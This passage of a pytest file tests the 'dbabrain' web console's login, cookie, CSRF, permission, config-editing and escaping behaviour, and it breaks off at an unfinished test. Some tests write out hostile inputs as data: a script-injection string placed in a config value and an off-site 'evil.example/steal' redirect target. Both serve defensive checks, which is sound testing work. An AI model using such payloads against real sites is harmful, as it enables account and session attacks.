"""The console must refuse everything to a stranger and render the estate to a signed-in operator.

:class:`~dbabrain.webhost.app.WebApp` is a plain request -> response function, so all of this runs
with no socket and no browser. What is being held down here:

* **No page past the login form is reachable without a session** — including the JSON endpoints,
  which have to answer 401 rather than hand back a login page a ``fetch()`` would parse as data.
* **The login cookie carries `Max-Age`.** One missing attribute is the whole difference between
  "signed in for three months" and "signed in until you close Chrome", and nothing else in the
  system would notice.
* **The sidebar lists all fourteen apps** on every page, in the docs' order, and clicking one
  shows that app — read from the config the store was synced with, which is what the mirror is for.
* **The overview shows what needs attention**, not everything at once: fourteen apps' worth of
  detail on one screen is how the two that are failing stop standing out.
* **Values reaching a page are escaped.** The store is now written to through a web form, so a
  config value is untrusted text on the way back out.
* **Every write is gated twice** — by the CSRF token and by the account's level — and a refusal
  says which, because an operator who cannot do a thing needs to know what it would take.
* **"Run now" queues, it does not run.** The console must never spawn the process itself; the row
  it writes is the whole of its side of that feature.
"""

from __future__ import annotations

import dataclasses
import json
import os
import re
import shutil
import sqlite3
import time
from pathlib import Path

import pytest

from conftest import console_settings, write_catalogued_data, shipped_config

from dbabrain.db import config_sync
from dbabrain.db.config_store import ConfigStore
from dbabrain.db.run_requests import RunRequestStore
from dbabrain.db.web_auth_store import WebAuthStore
from dbabrain.lib import web_auth
from dbabrain.webhost.app import Request, WebApp, _schedule_text

REPO_ROOT = Path(__file__).resolve().parents[2]
PASSWORD = "console-password-1"


@pytest.fixture(autouse=True)
def cheap_kdf(monkeypatch):
    """The KDF at its floor. See tests/lib/test_web_auth.py — the cost is asserted there, not here."""
    monkeypatch.setattr(web_auth, "PBKDF2_ITERATIONS", 1000)


@pytest.fixture(scope="module")
def _template(tmp_path_factory) -> tuple[Path, Path]:
    """One synced store and one data copy, built once for the whole module.

    Every test below wants the same starting point: the real ``data/`` mirrored into a store, with
    two accounts. Building that per test meant copying the folder and syncing 362 records thirty
    times over, which was most of this file's runtime. It is built once here and each test gets a
    **file copy**, so the tests still cannot see each other's writes.
    """
    root = tmp_path_factory.mktemp("console-template")
    data = write_catalogued_data(root / "data")
    store_path = root / "template.sqlite"
    config_sync.sync(ConfigStore(store_path), data_dir=data, actor="test")
    auth = WebAuthStore(store_path)
    auth.create_user(username="thanh", password=PASSWORD, level=100, display_name="Thanh")
    auth.create_user(username="viewer", password=PASSWORD, level=1, display_name="Viewer")
    # Fold the write-ahead log back into the file before anything copies it. The store opens
    # SQLite in WAL mode, so a freshly written row can live entirely in template.sqlite-wal —
    # and a plain file copy would then hand each test a store with the schema and none of the
    # rows, which fails as "wrong password" rather than as "missing data".
    checkpoint = sqlite3.connect(store_path)
    checkpoint.execute("PRAGMA wal_checkpoint(TRUNCATE)")
    checkpoint.close()
    return store_path, data


@pytest.fixture()
def data_copy(_template) -> Path:
    return _template[1]


@pytest.fixture()
def console(tmp_path: Path, _template) -> WebApp:
    """A console over a private copy of the template store, with its own writable data folder.

    The data folder is copied per test rather than shared, because the edit tests write to it —
    a save rebuilds ``data/<file>.json``, which is the point of them.
    """
    template_store, template_data = _template
    store_path = tmp_path / "dbabrain.sqlite"
    shutil.copy(template_store, store_path)
    data = tmp_path / "data"
    shutil.copytree(template_data, data)
    logs = tmp_path / "logs"
    logs.mkdir()
    (logs / "metrics.log").write_text("\n".join(
        f"2026-08-21 08:{i // 60:02d}:{i % 60:02d}|"
        f"{'ERROR' if i % 50 == 0 else 'LOGGING'}|metrics|host|metrics.collect|line {i}"
        for i in range(250)) + "\n", encoding="utf-8")
    (logs / "telegram.log").write_text(
        "2026-08-21 09:00:00|WARNING|telegram|host|send|queued\n"
        "Traceback (most recent call last):\n", encoding="utf-8")
    (logs / "metrics_20260819.log").write_text("rotated\n", encoding="utf-8")
    # Which log the page opens on is "whichever moved last", and three files written in the
    # same millisecond do not have a last. Stamped explicitly so the order is the fixture's
    # statement rather than the filesystem's timestamp resolution.
    now = time.time()
    os.utime(logs / "metrics.log", (now - 600, now - 600))
    os.utime(logs / "metrics_20260819.log", (now - 86400, now - 86400))
    os.utime(logs / "telegram.log", (now, now))
    return WebApp(auth_store=WebAuthStore(store_path), config_store=ConfigStore(store_path),
                  ops_store=None, request_store=RunRequestStore(store_path),
                  data_dir=data, log_dir=logs, settings=console_settings())


def csrf_of(console: WebApp, cookie: str) -> str:
    """The token the console issued with this session.

    Read from the session rather than scraped off a page, because a viewer's pages carry no token
    at all — there is nothing on them to submit. A test that needed one from the markup would be
    asserting the absence of edit controls by accident.
    """
    session = console.auth.resolve_session(cookie.split("=", 1)[1])
    assert session is not None, "not signed in"
    return str(session["csrf_token"])


def users_on_disk(console: WebApp) -> list[dict]:
    path = Path(console.data_dir) / "telegram_users.json"
    return json.loads(path.read_text(encoding="utf-8"))["telegram_users"]


def get(path: str, *, cookie: str = "", **query: str) -> Request:
    return Request(method="GET", path=path,
                   query={key: [value] for key, value in query.items()},
                   headers={"cookie": cookie} if cookie else {})


LOGIN_TOKEN = "a-token-as-the-sign-in-page-gives-one-000"


def post_form(path: str, fields: dict[str, str], *, cookie: str = "") -> Request:
    from urllib.parse import urlencode

    headers = {"content-type": "application/x-www-form-urlencoded"}
    if path.endswith("/login"):
        # As a browser that opened the page posts it: the form's token, and the cookie that came with it.
        fields, cookie = {"csrf": LOGIN_TOKEN, **fields}, cookie or f"dbabrain_session_login={LOGIN_TOKEN}"
    if cookie:
        headers["cookie"] = cookie
    return Request(method="POST", path=path, headers=headers,
                   body=urlencode(fields).encode("utf-8"), client_ip="10.0.0.5")


def cookie_from(response) -> str:
    """The ``name=value`` pair a browser would send back, from the Set-Cookie header."""
    for name, value in response.headers:
        if name == "Set-Cookie":
            return value.split(";")[0]
    raise AssertionError("no Set-Cookie header on the response")


def _try(console: WebApp, username: str, password: str):
    return console.handle(post_form("/dbabrain/login", {"username": username, "password": password}))


def sign_in(console: WebApp, username: str = "thanh", password: str = PASSWORD):
    response = _try(console, username, password)
    assert response.status == 303, "a good login must redirect, not re-render the form"
    return cookie_from(response)


# --------------------------------------------------------------------------- #
# Who owns which URL
# --------------------------------------------------------------------------- #
def test_the_console_claims_only_its_own_prefix(console: WebApp) -> None:
    """The report URLs must keep working exactly as they did; the console is a prefix beside them."""
    assert console.owns("/dbabrain") and console.owns("/dbabrain/login")
    assert not console.owns("/report_dba/database-inventory.html")
    assert not console.owns("/dbabrain_other/page.html"), (
        "prefix matching must be on a path segment, or a sibling mount is swallowed")


# --------------------------------------------------------------------------- #
# Nothing without a session
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize("path", ["/dbabrain/", "/dbabrain/dashboard"])
def test_a_page_without_a_session_redirects_to_the_login_form(console: WebApp, path: str) -> None:
    response = console.handle(get(path))
    assert response.status == 303
    assert dict(response.headers)["Location"].startswith("/dbabrain/login")


@pytest.mark.parametrize("path", ["/dbabrain/api/session", "/dbabrain/api/apps", "/dbabrain/api/config"])
def test_an_api_without_a_session_answers_401_json(console: WebApp, path: str) -> None:
    """A fetch() must get an error it can read, not a login page it would parse as data."""
    response = console.handle(get(path))
    assert response.status == 401
    assert response.content_type.startswith("application/json")
    assert json.loads(response.body)["error"] == "not authenticated"


def test_a_forged_cookie_is_not_a_session(console: WebApp) -> None:
    response = console.handle(get("/dbabrain/", cookie="dbabrain_session=made-up-token"))
    assert response.status == 303


# --------------------------------------------------------------------------- #
# Signing in
# --------------------------------------------------------------------------- #
def test_the_login_cookie_survives_closing_the_browser(console: WebApp) -> None:
    """`Max-Age` is the requirement. Without it the browser drops the cookie on exit."""
    response = console.handle(post_form("/dbabrain/login",
                                        {"username": "thanh", "password": PASSWORD}))
    header = next(value for name, value in response.headers if name == "Set-Cookie")
    assert "Max-Age=" in header, "a cookie with no Max-Age is discarded when the browser closes"
    max_age = int(header.split("Max-Age=")[1].split(";")[0])
    days = console.settings.session_days
    assert (days - 1) * 86400 < max_age <= days * 86400
    assert "HttpOnly" in header, "the token must be unreachable from any script on the page"
    assert "SameSite=Lax" in header


def test_a_wrong_password_re_renders_the_form_and_signs_nobody_in(console: WebApp) -> None:
    response = console.handle(post_form("/dbabrain/login",
                                        {"username": "thanh", "password": "wrong"}))
    assert response.status == 401
    assert not any(name == "Set-Cookie" and value.startswith("dbabrain_session=") for name, value in response.headers)
    assert b"Wrong username or password" in response.body


def test_the_form_says_the_same_thing_for_an_unknown_user_as_for_a_wrong_password(
        console: WebApp) -> None:
    """Otherwise the login page is a way to find out who works here."""
    unknown = console.handle(post_form("/dbabrain/login",
                                       {"username": "ghost", "password": PASSWORD}))
    wrong = console.handle(post_form("/dbabrain/login",
                                     {"username": "thanh", "password": "nope"}))
    assert unknown.status == wrong.status == 401
    assert b"Wrong username or password" in unknown.body
    assert b"Wrong username or password" in wrong.body


def test_signing_in_reaches_the_dashboard(console: WebApp) -> None:
    cookie = sign_in(console)
    response = console.handle(get("/dbabrain/", cookie=cookie))
    assert response.status == 200
    assert b"dbabrain console" in response.body
    assert b"Thanh" in response.body


def test_the_login_page_redirects_someone_already_signed_in(console: WebApp) -> None:
    cookie = sign_in(console)
    response = console.handle(get("/dbabrain/login", cookie=cookie))
    assert response.status == 303 and dict(response.headers)["Location"] == "/dbabrain/"


def test_signing_out_revokes_the_session_and_clears_the_cookie(console: WebApp) -> None:
    cookie = sign_in(console)
    response = console.handle(post_form("/dbabrain/logout", {"csrf": csrf_of(console, cookie)},
                                        cookie=cookie))
    assert response.status == 303
    header = next(value for name, value in response.headers if name == "Set-Cookie")
    assert "Max-Age=0" in header
    assert console.handle(get("/dbabrain/", cookie=cookie)).status == 303, (
        "the token must stop working server-side, not only be dropped by the browser")


def test_a_link_cannot_sign_anyone_out(console: WebApp) -> None:
    """A GET signed out with no token, so any page - an <img src> on a wiki - ended a session
    (review 0.25.0, B6.3). It goes to the dashboard now and the session stays."""
    cookie = sign_in(console)
    response = console.handle(get("/dbabrain/logout", cookie=cookie))
    assert response.status == 303 and dict(response.headers)["Location"] == "/dbabrain/"
    assert console.handle(get("/dbabrain/", cookie=cookie)).status == 200


def test_a_sign_out_without_the_form_s_token_is_refused(console: WebApp) -> None:
    cookie = sign_in(console)
    assert console.handle(post_form("/dbabrain/logout", {}, cookie=cookie)).status == 403
    assert console.handle(get("/dbabrain/", cookie=cookie)).status == 200


def test_the_sign_out_form_carries_the_session_s_token(console: WebApp) -> None:
    cookie = sign_in(console)
    page = console.handle(get("/dbabrain/", cookie=cookie)).body.decode("utf-8")
    form = page[page.index('action="/dbabrain/logout"'):]
    assert f'name="csrf" value="{csrf_of(console, cookie)}"' in form[:400]


def test_the_next_parameter_cannot_send_a_user_off_site(console: WebApp) -> None:
    """A login form is exactly where an open redirect gets used."""
    response = console.handle(post_form(
        "/dbabrain/login",
        {"username": "thanh", "password": PASSWORD, "next": "https://evil.example/steal"}))
    assert dict(response.headers)["Location"] == "/dbabrain/"


def test_a_sign_in_naming_no_page_lands_on_the_reports_when_this_listener_serves_them(console: WebApp) -> None:
    """2.1 (1.523): the reports are what people sign in for; the console is one link away from them."""
    console.reports_mount = "report_dba"
    try:
        response = console.handle(post_form("/dbabrain/login", {"username": "thanh", "password": PASSWORD}))
        assert dict(response.headers)["Location"] == "/report_dba/"
        response = console.handle(post_form(
            "/dbabrain/login", {"username": "thanh", "password": PASSWORD, "next": "/dbabrain/app/metrics"}))
        assert dict(response.headers)["Location"] == "/dbabrain/app/metrics", "a page named is still the page"
    finally:
        console.reports_mount = ""


def _fresh_console(tmp_path: Path, data_copy: Path) -> WebApp:
    store_path = tmp_path / "fresh.sqlite"
    config = ConfigStore(store_path)
    config_sync.sync(config, data_dir=data_copy, actor="test")
    return WebApp(auth_store=WebAuthStore(store_path), config_store=config, data_dir=data_copy, settings=console_settings())


def test_a_visit_makes_no_account_and_the_page_says_how_the_first_is_made(tmp_path: Path, data_copy: Path) -> None:
    """2.10.0.11: the first visit made ``admin`` / ``admin`` and the page printed it, on every address of the network."""
    app = _fresh_console(tmp_path, data_copy)
    body = app.handle(get("/dbabrain/login")).body

    assert b"dbabrain webhost bootstrap-admin" in body and b"admin</code> / <code>admin" not in body
    assert app.auth.get_user("admin") is None
    assert _try(app, "admin", "admin").status == 401
    assert app.auth.get_user("admin") is None, "nor does a try at it"


def test_the_first_sign_in_must_change_the_password_before_anything_else(tmp_path: Path,
                                                                        data_copy: Path) -> None:
    app = _fresh_console(tmp_path, data_copy)
    first = app.auth.first_sign_in(actor="test")
    assert app.auth.get_user("admin")["password_hash"].startswith("pbkdf2_sha256$"), "stored as a hash, in the store"
    assert b"Nobody has signed in here yet" in app.handle(get("/dbabrain/login")).body
    cookie = sign_in(app, "admin", first)

    assert dict(app.handle(get("/dbabrain/", cookie=cookie)).headers)["Location"] == "/dbabrain/password"
    assert app.handle(get("/dbabrain/api/apps", cookie=cookie)).status == 403
    assert b"Choose a new password" in app.handle(get("/dbabrain/password", cookie=cookie)).body

    token = csrf_of(app, cookie)
    weak = app.handle(post_form("/dbabrain/password", {
        "csrf": token, "current_password": first, "new_password": "short",
        "new_password_again": "short"}, cookie=cookie))
    assert weak.status == 400

    changed = app.handle(post_form("/dbabrain/password", {
        "csrf": token, "current_password": first, "new_password": "N3w-strong-pw",
        "new_password_again": "N3w-strong-pw"}, cookie=cookie))
    assert changed.status == 303
    fresh = cookie_from(changed)
    assert app.handle(get("/dbabrain/", cookie=fresh)).status == 200
    assert app.handle(get("/dbabrain/", cookie=cookie)).status == 303, "the old session ended"
    assert int(app.auth.get_user("admin")["must_change_password"]) == 0
    assert app.auth.authenticate(username="admin", password=first)[0] is None
    assert b"Nobody has signed in here yet" not in app.handle(get("/dbabrain/login")).body


def test_the_password_shipped_before_opens_nothing_on_a_node_nobody_signed_in_to(tmp_path: Path, data_copy: Path, monkeypatch) -> None:
    """A visit before 2.11 left ``admin`` / ``admin`` in the store. The upgrade leaves the row, and the password is known to everybody."""
    from dbabrain.lib import web_auth

    app = _fresh_console(tmp_path, data_copy)
    monkeypatch.setattr(web_auth, "check_password_quality", lambda text: text)
    app.auth.create_user(username="admin", password="admin", level=100, actor="bootstrap", must_change_password=True)

    answer = _try(app, "admin", "admin")
    assert answer.status == 403 and b"bootstrap-admin" in answer.body
    assert sign_in(app, "admin", app.auth.first_sign_in(actor="test")), "the command gives it another"


def test_reports_send_a_first_run_session_to_change_its_password(tmp_path: Path, data_copy: Path) -> None:
    from types import SimpleNamespace

    from tests.webhost.test_the_console_login_guards_reports_and_redirects import _get

    console = SimpleNamespace(prefix="/dbabrain", settings=SimpleNamespace(reports_require_login=True),
                              owns=lambda path: path.startswith("/dbabrain"),
                              current_session=lambda request: {"must_change_password": True})
    status, headers, _ = _get(tmp_path, console, "/report_dba/page.html")

    assert status == 303 and headers["Location"] == "/dbabrain/password"


# --------------------------------------------------------------------------- #
# The dashboard
# --------------------------------------------------------------------------- #
def test_the_console_knows_every_app_that_is_installed(console: WebApp) -> None:
    blocks = console.app_blocks()
    # A *package*, not merely a directory: `dbabrain/assets` holds the shipped SQL and scripts and
    # is data, not a component. `tests/tree/test_docs_cover_every_component.py` draws the same line the
    # same way, and the console's app list has to agree with it.
    packages = {p.name for p in (REPO_ROOT / "dbabrain").iterdir()
                if p.is_dir() and not p.name.startswith("__") and (p / "__init__.py").exists()}
    # Counted from the tree rather than written down. This asserted `== 14` until a distribution
    # shipped thirteen of them, and then a correct console failed a test for agreeing with the
    # install it was running in. The property is "the console lists what is there", and the number
    # is a consequence.
    assert len(blocks) == len(packages)
    assert {block["app_code"] for block in blocks} == packages
    assert [block["ord"] for block in blocks] == sorted(block["ord"] for block in blocks)


def test_the_sidebar_lists_every_app_in_order_on_every_page(console: WebApp) -> None:
    """The same names in the same place on every page is the whole point of a fixed list."""
    cookie = sign_in(console)
    order = [block["app_code"] for block in console.app_blocks()]
    for url in ("/dbabrain/", "/dbabrain/app/metrics", "/dbabrain/config/telegram_users.json",
                "/dbabrain/config/telegram_users.json/telegram_users/100000001"):
        html = console.handle(get(url, cookie=cookie)).body.decode()
        links = re.findall(r'href="/dbabrain/app/([a-z_]+)"', html)
        # Sliced to the sidebar's own length rather than to a remembered 14: a page may carry app
        # links below the sidebar, and the number of apps depends on what this distribution
        # installs.
        assert links[:len(order)] == order, f"{url} lost or reordered the app list"


def test_the_sidebar_marks_which_app_is_open(console: WebApp) -> None:
    cookie = sign_in(console)
    html = console.handle(get("/dbabrain/app/telegram", cookie=cookie)).body.decode()
    active = re.search(r'<a class="item active" href="/dbabrain/app/([a-z_]+)"', html)
    assert active and active.group(1) == "telegram"


def test_a_config_page_keeps_its_app_highlighted(console: WebApp) -> None:
    """Descending into a file must not lose which app you are in."""
    cookie = sign_in(console)
    html = console.handle(get("/dbabrain/config/metric_definitions.json", cookie=cookie)).body.decode()
    active = re.search(r'<a class="item active" href="/dbabrain/app/([a-z_]+)"', html)
    assert active and active.group(1) == "metrics"


def test_clicking_an_app_shows_that_app(console: WebApp) -> None:
    cookie = sign_in(console)
    html = console.handle(get("/dbabrain/app/telegram", cookie=cookie)).body.decode()
    assert "Telegram App" in html
    assert "APP-TELEGRAM" in html
    assert "Metrics Engine" not in html.split('<section class="detail">')[1], (
        "the detail pane shows one app, not all of them")


def test_an_unknown_app_is_a_404_not_a_silent_fallback(console: WebApp) -> None:
    """Falling back to the first app would make a stale link look like it worked."""
    cookie = sign_in(console)
    response = console.handle(get("/dbabrain/app/invented", cookie=cookie))
    assert response.status == 404
    assert b"No app called" in response.body


def test_the_overview_counts_the_estate(console: WebApp) -> None:
    cookie = sign_in(console)
    html = console.handle(get("/dbabrain/", cookie=cookie)).body.decode()
    assert "Overview" in html
    expected_apps = len(console.app_blocks())
    assert re.search(rf'<div class="n">{expected_apps}</div>\s*<div class="l">apps</div>', html), (
        "the overview's app count and the sidebar disagree"
    )
    assert "Needs attention" in html


def test_a_block_carries_the_schedule_of_the_commands_it_owns(console: WebApp) -> None:
    """"Daemon repeats every 10s" is the kind of thing the block has to say out loud."""
    telegram = next(b for b in console.app_blocks() if b["app_code"] == "telegram")
    command = telegram["commands"][0]
    assert command["app_command_id"] == "APP-TELEGRAM"
    assert command["repeat_interval"] == 1
    assert command["schedule_text"] == "every 1s"
    assert command["timeout"] == 300
    assert "python -m dbabrain.telegram.cli" in command["command_text"]


def test_an_app_with_no_scheduled_command_says_so_rather_than_looking_broken(
        console: WebApp) -> None:
    lib = next(b for b in console.app_blocks() if b["app_code"] == "lib")
    assert lib["commands"] == []
    cookie = sign_in(console)
    body = console.handle(get("/dbabrain/app/lib", cookie=cookie)).body
    assert b"No scheduled command" in body


def test_a_block_lists_the_config_it_owns_with_a_record_count(console: WebApp) -> None:
    metrics = next(b for b in console.app_blocks() if b["app_code"] == "metrics")
    files = {item["source_file"]: item["records"] for item in metrics["config"]}
    # The numbers are the fixture's, and the point is which rows they count: the collection's
    # records and not the `__document__` row that carries a file's top-level keys.
    assert files["metric_definitions.json"] == 2, "the __document__ row is not a record"
    assert files["db_instances.json"] == 1


@pytest.mark.parametrize(
    "window,expected",
    [
        ({"repeat_interval": 10}, "every 10s"),
        ({"repeat_interval": 120}, "every 2m"),
        ({"repeat_interval": 3600}, "every 1h"),
        ({"repeat_interval": 0}, "runs once and stays up"),
        ({"repeat_interval": -1}, "manual only"),
        ({}, "no schedule"),
        ({"repeat_interval": 60, "from_hour": 8, "to_hour": 20}, "every 1m, 08:00-20:59"),
    ],
)
def test_a_schedule_reads_the_way_an_operator_says_it(window: dict, expected: str) -> None:
    """`repeat_interval: 0` means run-once-and-stay-up; "every 0 seconds" reads as a broken clock.

    The window goes through the scheduler's parser first, as the console reads it (rules R20)."""
    from dbabrain.lib.time_window import window_of

    assert _schedule_text(window_of({"time_window": window})) == expected


def test_an_app_page_renders_without_the_run_history(console: WebApp) -> None:
    """A store that cannot answer job_runs must cost the status column, not the whole page."""
    cookie = sign_in(console)
    response = console.handle(get("/dbabrain/app/metrics", cookie=cookie))
    assert response.status == 200
    assert b"no run history" in response.body
    assert b"APP-METRICS" in response.body


# --------------------------------------------------------------------------- #
# API + escaping
# --------------------------------------------------------------------------- #
def test_the_session_api_reports_who_is_signed_in(console: WebApp) -> None:
    cookie = sign_in(console, "viewer")
    payload = json.loads(console.handle(get("/dbabrain/api/session", cookie=cookie)).body)
    assert payload["username"] == "viewer" and payload["level"] == 1


def test_the_config_api_returns_the_mirrored_records(console: WebApp) -> None:
    cookie = sign_in(console)
    response = console.handle(get("/dbabrain/api/config", cookie=cookie,
                                  source_file="reports_config.json"))
    items = json.loads(response.body)["items"]
    assert {item["source_file"] for item in items} == {"reports_config.json"}
    assert any(item["payload"].get("report_code") for item in items)


def test_a_config_value_containing_markup_is_escaped_on_the_page(tmp_path: Path,
                                                                 data_copy: Path) -> None:
    """The store is written to through a web form, so what comes back out is untrusted text."""
    data = tmp_path / "data"
    shutil.copytree(data_copy, data)
    path = data / "webhost_config.json"
    payload = json.loads(path.read_text(encoding="utf-8"))
    payload["apps"][0]["summary"] = '</p><script>alert("xss")</script>'
    path.write_text(json.dumps(payload, indent=4), encoding="utf-8")

    store_path = tmp_path / "xss.sqlite"
    config = ConfigStore(store_path)
    config_sync.sync(config, data_dir=data, actor="test")
    auth = WebAuthStore(store_path)
    auth.create_user(username="thanh", password=PASSWORD, level=100)
    app = WebApp(auth_store=auth, config_store=config, data_dir=data, settings=console_settings())

    cookie = sign_in(app)
    # The tampered summary is on the first app's own page, which is where a summary is shown.
    first = app.app_blocks()[0]["app_code"]
    body = app.handle(get(f"/dbabrain/app/{first}", cookie=cookie)).body
    assert b"<script>alert" not in body
    assert b"&lt;script&gt;alert" in body


def test_an_unknown_console_page_is_a_404_not_a_redirect_loop(console: WebApp) -> None:
    cookie = sign_in(console)
    response = console.handle(get("/dbabrain/nope", cookie=cookie))
    assert response.status == 404


def test_a_failure_inside_the_console_is_a_page_not_a_dropped_connection(console: WebApp,
                                                                        monkeypatch) -> None:
    """This process also serves the reports; an escaping exception looks like the worker being down."""
    monkeypatch.setattr(console, "app_blocks",
                        lambda: (_ for _ in ()).throw(RuntimeError("store is gone")))
    cookie = sign_in(console)
    response = console.handle(get("/dbabrain/", cookie=cookie))
    assert response.status == 500
    assert b"store is gone" in response.body


# --------------------------------------------------------------------------- #
# Editing config
# --------------------------------------------------------------------------- #
NEW_USER = {
    "user_id": "424242", "is_bot": False, "user_type": 10, "first_name": "Web",
    "last_name": "", "username": "webadded", "language_code": "en", "status": "active",
    "note": "Added from the console.",
}


def test_a_config_file_page_lists_its_records(console: WebApp) -> None:
    cookie = sign_in(console)
    response = console.handle(get("/dbabrain/config/telegram_users.json", cookie=cookie))
    assert response.status == 200
    assert b"telegram_users" in response.body
    assert b"100000001" in response.body, "the record keys are what an operator clicks"


def test_a_record_page_shows_the_json_that_will_be_saved(console: WebApp) -> None:
    """A JSON editor, not a generated form: these records have no fixed shape."""
    cookie = sign_in(console)
    response = console.handle(
        get("/dbabrain/config/telegram_users.json/telegram_users/100000001", cookie=cookie))
    assert response.status == 200
    assert b"operator" in response.body
    assert b"<textarea" in response.body


def test_saving_a_new_record_writes_the_store_and_the_file(console: WebApp) -> None:
    """The file is what the apps read; a save that stopped at the store would do nothing."""
    cookie = sign_in(console)
    response = console.handle(post_form(
        "/dbabrain/config/telegram_users.json/telegram_users",
        {"confirm_password": PASSWORD, "csrf": csrf_of(console, cookie), "payload": json.dumps(NEW_USER)}, cookie=cookie))

    assert response.status == 303
    assert "saved=inserted" in dict(response.headers)["Location"]
    assert any(user["user_id"] == "424242" for user in users_on_disk(console))
    assert console.config.get_item(source_file="telegram_users.json",
                                   collection="telegram_users", item_key="424242") is not None


def test_editing_a_record_bumps_its_revision_and_records_the_author(console: WebApp) -> None:
    cookie = sign_in(console)
    token = csrf_of(console, cookie)
    record = dict(users_on_disk(console)[0])
    record["user_type"] = 42
    console.handle(post_form(
        f"/dbabrain/config/telegram_users.json/telegram_users/{record['user_id']}",
        {"confirm_password": PASSWORD, "csrf": token, "payload": json.dumps(record)}, cookie=cookie))

    row = console.config.get_item(source_file="telegram_users.json",
                                  collection="telegram_users", item_key=record["user_id"])
    assert row["revision"] == 2
    assert row["updated_by"] == "thanh"
    assert json.loads(row["item_json"])["user_type"] == 42


def test_a_save_whose_browser_closed_is_saved_whole_and_shown_on_the_next_load(console: WebApp, tmp_path: Path) -> None:
    """UC-314-TC05: the request is sent and the browser gone before a byte of the answer."""
    import socket
    import threading
    from http.server import ThreadingHTTPServer
    from urllib.parse import urlencode

    from dbabrain.webhost import server

    cookie = sign_in(console)
    record = {**users_on_disk(console)[0], "user_type": 43}
    form = urlencode({"confirm_password": PASSWORD, "csrf": csrf_of(console, cookie), "payload": json.dumps(record)}).encode()
    path = f"/dbabrain/config/telegram_users.json/telegram_users/{record['user_id']}"
    reports = tmp_path / "report_dba"
    reports.mkdir()
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), server.make_handler(directory=str(tmp_path), mount="report_dba", latest="l.html", latest_glob="*_n.html",
                                                                      root=reports, console=console))
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    try:
        port = httpd.server_address[1]
        with socket.create_connection(("127.0.0.1", port), timeout=10) as browser:
            browser.sendall((f"POST {path} HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nOrigin: http://127.0.0.1:{port}\r\nCookie: {cookie}\r\n"
                             f"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(form)}\r\n\r\n").encode() + form)
            # Gone at once: nothing waits for the answer, and what the server writes finds nobody.
        until = time.time() + 20
        while time.time() < until and users_on_disk(console)[0].get("user_type") != 43:
            time.sleep(0.05)
    finally:
        httpd.shutdown()
        httpd.server_close()
    assert users_on_disk(console)[0]["user_type"] == 43 and len(users_on_disk(console)) > 1
    row = console.config.get_item(source_file="telegram_users.json", collection="telegram_users", item_key=record["user_id"])
    assert json.loads(row["item_json"])["user_type"] == 43
    assert b"43" in console.handle(get(path, cookie=cookie)).body


def test_retiring_a_record_from_the_console_keeps_its_row(console: WebApp) -> None:
    cookie = sign_in(console)
    token = csrf_of(console, cookie)
    target = users_on_disk(console)[0]["user_id"]
    response = console.handle(post_form(
        f"/dbabrain/config/telegram_users.json/telegram_users/{target}/delete",
        {"confirm_password": PASSWORD, "csrf": token}, cookie=cookie))

    assert response.status == 303
    assert not any(user["user_id"] == target for user in users_on_disk(console))
    kept = [row for row in console.config.list_items(source_file="telegram_users.json",
                                                     include_inactive=True)
            if row["item_key"] == target]
    assert len(kept) == 1 and kept[0]["is_active"] == 0


def test_a_refused_edit_explains_itself_and_changes_nothing(console: WebApp) -> None:
    cookie = sign_in(console)
    before = users_on_disk(console)
    response = console.handle(post_form(
        "/dbabrain/config/telegram_users.json/telegram_users",
        {"confirm_password": PASSWORD, "csrf": csrf_of(console, cookie), "payload": json.dumps({"username": "no-key"})},
        cookie=cookie))

    assert response.status == 400
    assert b"user_id" in response.body, "the refusal has to name the field that is missing"
    assert users_on_disk(console) == before


def test_malformed_json_is_refused_before_anything_is_written(console: WebApp) -> None:
    cookie = sign_in(console)
    response = console.handle(post_form(
        "/dbabrain/config/telegram_users.json/telegram_users",
        {"csrf": csrf_of(console, cookie), "payload": "{not json"}, cookie=cookie))
    assert response.status == 400
    assert b"not valid JSON" in response.body


def test_the_retired_records_are_hidden_until_asked_for(console: WebApp) -> None:
    cookie = sign_in(console)
    token = csrf_of(console, cookie)
    target = users_on_disk(console)[0]["user_id"]
    console.handle(post_form(
        f"/dbabrain/config/telegram_users.json/telegram_users/{target}/delete",
        {"confirm_password": PASSWORD, "csrf": token}, cookie=cookie))

    # Asserted on the row marker, not on the word: the page's own hint text explains what
    # retiring does, so a substring search for it matches whether or not any row is shown.
    plain = console.handle(get("/dbabrain/config/telegram_users.json", cookie=cookie)).body
    assert b'<tr class="retired">' not in plain
    assert target.encode() not in plain

    shown = console.handle(
        get("/dbabrain/config/telegram_users.json", cookie=cookie, retired="1")).body
    assert b'<tr class="retired">' in shown and target.encode() in shown


# --------------------------------------------------------------------------- #
# The two gates on every write
# --------------------------------------------------------------------------- #
def test_a_write_without_the_csrf_token_is_refused(console: WebApp) -> None:
    """SameSite=Lax already blocks the cross-site POST; this is the second lock."""
    cookie = sign_in(console)
    before = users_on_disk(console)
    response = console.handle(post_form(
        "/dbabrain/config/telegram_users.json/telegram_users",
        {"csrf": "not-the-token", "payload": json.dumps(NEW_USER)}, cookie=cookie))

    assert response.status == 403
    assert b"came from somewhere else" in response.body
    assert users_on_disk(console) == before


def test_a_write_with_no_csrf_field_at_all_is_refused(console: WebApp) -> None:
    cookie = sign_in(console)
    response = console.handle(post_form(
        "/dbabrain/config/telegram_users.json/telegram_users",
        {"payload": json.dumps(NEW_USER)}, cookie=cookie))
    assert response.status == 403


def test_a_viewer_reads_no_configuration_and_changes_none(console: WebApp) -> None:
    """What the configuration names - every server's address, its logins, the refs of their passwords, who may do
    what - was read by any account that could sign in (2.7.0.63, the review of 2026-12-22, N-08)."""
    cookie = sign_in(console, "viewer")
    for path in ("/dbabrain/config/telegram_users.json", "/dbabrain/config/telegram_users.json/telegram_users/100000001",
                 "/dbabrain/config/db_instances.json"):
        refused = console.handle(get(path, cookie=cookie))
        assert refused.status == 403 and b"needs a higher level than viewer has (1)" in refused.body, path
        assert b"100000001" not in refused.body
    assert json.loads(console.handle(get("/dbabrain/api/config", cookie=cookie)).body)["items"] == []

    before = users_on_disk(console)
    response = console.handle(post_form(
        "/dbabrain/config/telegram_users.json/telegram_users",
        {"csrf": csrf_of(console, cookie), "payload": json.dumps(NEW_USER)}, cookie=cookie))
    assert response.status == 403
    assert b"needs level 100" in response.body
    assert users_on_disk(console) == before


def test_an_editor_reads_what_it_edits_and_a_permission_file_is_the_admins(console: WebApp) -> None:
